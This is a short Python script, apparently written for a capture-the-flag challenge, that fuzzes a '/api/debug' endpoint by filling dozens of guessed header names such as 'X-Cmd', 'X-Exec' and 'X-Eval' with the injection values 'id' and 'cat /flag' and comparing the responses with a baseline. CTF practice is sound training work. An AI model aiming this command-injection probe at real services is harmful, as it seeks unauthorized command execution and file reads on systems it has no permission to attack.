#!/usr/bin/env python3
"""Shotgun header names on GET /api/debug (many headers in one request), values 'id'/'cat /flag'."""
import sys, urllib.request, urllib.error, time
sys.path.insert(0, '/home/thinh/ctf/bypassctf/scratch/73')
import gw

NAMES = ["X-Cmd","X-Command","X-Exec","X-Shell","X-Debug-Cmd","X-Debug-Command","X-Debug-Exec",
         "X-Debug-Shell","X-Query","X-Debug-Query","X-Input","X-Code","X-Run","X-Tool","X-Action",
         "X-Op","X-Operator","X-Admin","X-Service","X-Internal","X-Sandbox","X-Sandbox-Mode",
         "X-Bypass","X-Env","X-File","X-Path","X-Debug","X-Debug-Token","X-Debug-Key",
         "X-Shell-Cmd","X-Shell-Command","Command","Cmd","Exec","Shell","Query","X-Arg","X-Args",
         "X-Config","X-Note","X-Debug-Script","X-Script","X-Eval","X-Expression","X-Payload"]

def get(headers):
    r = urllib.request.Request(gw.BASE + "/api/debug", headers=headers)
    try:
        with urllib.request.urlopen(r, timeout=15) as resp: return resp.status, resp.read()
    except urllib.error.HTTPError as e: return e.code, e.read()

def main():
    st0, b0 = get({"user-agent": gw.UA})
    print("baseline", st0, b0[:120], flush=True)
    for val in ["id", "cat /flag", "/flag"]:
        h = {"user-agent": gw.UA}
        for n in NAMES: h[n] = val
        try: st, b = get(h)
        except Exception as e: print("ERR", e); time.sleep(1); continue
        print("value", val, "=>", st, "same", st == st0 and b == b0, b[:150], flush=True)
        time.sleep(0.8)
    print("DONE", flush=True)

if __name__ == '__main__':
    main()
